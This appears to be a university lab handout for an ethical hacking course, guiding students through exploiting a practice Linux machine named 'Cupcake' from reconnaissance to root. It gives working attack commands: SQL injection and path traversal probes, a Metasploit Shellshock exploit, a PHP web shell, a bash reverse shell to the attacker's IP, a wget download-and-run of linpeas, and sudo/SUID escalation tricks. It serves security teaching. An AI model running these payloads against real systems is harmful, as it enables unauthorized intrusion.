# Activity 4.1 - Exploiting Cupcake
**SEC-335: Ethical Hacking & Penetration Testing**

---

## 📋 Quick Reference

**Target:** Cupcake (Linux system)  
**Your Attack Box:** Kali Linux  
**Goal:** Gain root access and capture flags  
**Time Estimate:** 2-3 hours  

---

## ✅ Pre-Lab Checklist

Before you start, make sure you have:
- [ ] Kali Linux VM powered on and updated
- [ ] Network connectivity to target network
- [ ] Target IP address or network range identified
- [ ] Lab notebook ready for documentation
- [ ] VPN connected (if remote)

---

## 🎯 Objectives

By the end of this activity, you will:
1. Discover live hosts on the network
2. Identify open ports and running services
3. Find and exploit at least one vulnerability
4. Escalate privileges to root
5. Capture all required flags
6. Document the complete attack chain

---

## 📖 Step-by-Step Guide

### PHASE 1: Reconnaissance (15-20 minutes)

#### Step 1.1: Find Live Hosts

**What you're doing:** Discovering which systems are alive on the network
```bash
# Quick ping sweep
nmap -sn 10.0.17.0/24

# Alternative: faster scan with fping
fping -a -g 10.0.17.0/24 2>/dev/null
```

**Document:**
- List all live IP addresses
- Identify which one is likely "Cupcake"

---

#### Step 1.2: Scan Target Ports

**What you're doing:** Finding which network services are running
```bash
# Quick scan of common ports
nmap -sV <cupcake_ip>

# If time allows: full port scan
nmap -p- -sV <cupcake_ip>

# Don't forget UDP!
sudo nmap -sU --top-ports 20 <cupcake_ip>
```

**Look for:**
- SSH (22)
- HTTP/HTTPS (80/443)
- FTP (21)
- MySQL (3306)
- Any unusual ports

**Document:** Create a table like this:

| Port | Service | Version |
|------|---------|---------|
| 22   | SSH     | OpenSSH 7.6 |
| 80   | HTTP    | Apache 2.4.29 |

---

### PHASE 2: Enumeration (20-30 minutes)

#### Step 2.1: Enumerate Web Services (if HTTP/HTTPS found)

**What you're doing:** Finding hidden directories and files
```bash
# Directory brute-force
gobuster dir -u http://<cupcake_ip> -w /usr/share/wordlists/dirb/common.txt

# Alternative tool
dirb http://<cupcake_ip>

# Check for common files
curl http://<cupcake_ip>/robots.txt
curl http://<cupcake_ip>/README
```

**Look for:**
- Admin panels (`/admin`, `/login`)
- Upload directories (`/uploads`, `/files`)
- Database files (`/backup`, `/db`)
- Configuration files

---

#### Step 2.2: Enumerate SSH (if found)

**What you're doing:** Gathering SSH banner information
```bash
# Grab SSH banner
nc <cupcake_ip> 22

# Check authentication methods
nmap --script ssh-auth-methods <cupcake_ip>
```

---

#### Step 2.3: Check for Known Vulnerabilities

**What you're doing:** Finding exploits for discovered services
```bash
# Search for exploits
searchsploit apache 2.4.29
searchsploit openssh 7.6

# Check Metasploit database
msfconsole
msf6 > search apache 2.4
```

**Document:**
- Any CVEs found
- Exploits that look promising
- Service versions that are outdated

---

### PHASE 3: Vulnerability Assessment (15-20 minutes)

#### Step 3.1: Test for Web Vulnerabilities

**If web server is present, test for:**

**SQL Injection:**
```bash
# Test basic SQLi
curl "http://<cupcake_ip>/page.php?id=1'"

# Automated testing
sqlmap -u "http://<cupcake_ip>/page.php?id=1" --batch --dbs
```

**Directory Traversal:**
```bash
# Test LFI
curl "http://<cupcake_ip>/page.php?file=../../../../etc/passwd"
```

**File Upload:**
- Navigate to any upload forms in your browser
- Try uploading a PHP file
- Check if file execution is possible

---

#### Step 3.2: Run Vulnerability Scanner
```bash
# Comprehensive vulnerability scan
nmap --script vuln <cupcake_ip>

# Web vulnerability scan
nikto -h http://<cupcake_ip>
```

**Important:** Take notes on ALL findings, even if they seem minor!

---

### PHASE 4: Exploitation (30-45 minutes)

#### Step 4.1: Choose Your Exploit

Based on your findings, select the most promising vulnerability.

**Option A: Using Metasploit**
```bash
# Start Metasploit
msfconsole

# Search for your exploit
search <service_name>

# Example: exploiting a web service
use exploit/multi/http/apache_mod_cgi_bash_env_exec

# Configure exploit
show options
set RHOSTS <cupcake_ip>
set LHOST <your_ip>
set TARGETURI /cgi-bin/vulnerable_script

# Choose payload
set PAYLOAD linux/x86/meterpreter/reverse_tcp
set LPORT 4444

# Launch exploit
exploit
```

---

**Option B: Manual Exploitation (if Metasploit fails)**

**Example: Web Shell Upload**
```bash
# Create simple PHP shell
echo '<?php system($_GET["cmd"]); ?>' > shell.php

# Upload via vulnerable form
# Access: http://<cupcake_ip>/uploads/shell.php?cmd=whoami
```

**Example: Reverse Shell**
```bash
# Set up listener on your Kali box
nc -lvnp 4444

# On target (via web shell or other means), execute:
# bash -i >& /dev/tcp/<your_ip>/4444 0>&1
```

---

#### Step 4.2: Verify Access

**Once you get a shell:**
```bash
# Check who you are
whoami
id

# Check where you are
pwd
hostname

# Check network info
ifconfig
ip addr
```

**Document:**
- Current username
- Current privilege level
- Working directory

---

### PHASE 5: Post-Exploitation (30-45 minutes)

#### Step 5.1: Stabilize Your Shell (if needed)
```bash
# Upgrade to interactive shell
python -c 'import pty; pty.spawn("/bin/bash")'

# Or
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Background the shell
CTRL+Z

# On your Kali box
stty raw -echo; fg

# Press Enter twice

# Set terminal
export TERM=xterm
```

---

#### Step 5.2: Enumerate System for Privilege Escalation

**What you're doing:** Finding ways to become root
```bash
# Check sudo permissions
sudo -l

# Find SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Check for interesting files
find / -name "flag*.txt" 2>/dev/null
find / -name "*.conf" 2>/dev/null | grep -v proc

# Look for credentials
cat /etc/passwd
cat /home/*/.bash_history 2>/dev/null
```

**Download and run automated script:**
```bash
# On your Kali box, start web server
python3 -m http.server 8000

# On target
cd /tmp
wget http://<your_ip>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

---

#### Step 5.3: Escalate Privileges

**Common methods:**

**Method 1: Sudo Misconfiguration**
```bash
# If sudo -l shows something like: (ALL) NOPASSWD: /usr/bin/vim
sudo vim
:!bash
# Now you're root!
```

**Method 2: SUID Binary Exploitation**
```bash
# If you found /usr/bin/find with SUID bit
find . -exec /bin/bash -p \; -quit
```

**Method 3: Kernel Exploit**
```bash
# Check kernel version
uname -a

# Search for exploits
searchsploit linux kernel <version>

# Download, compile, and run (if applicable)
```

---

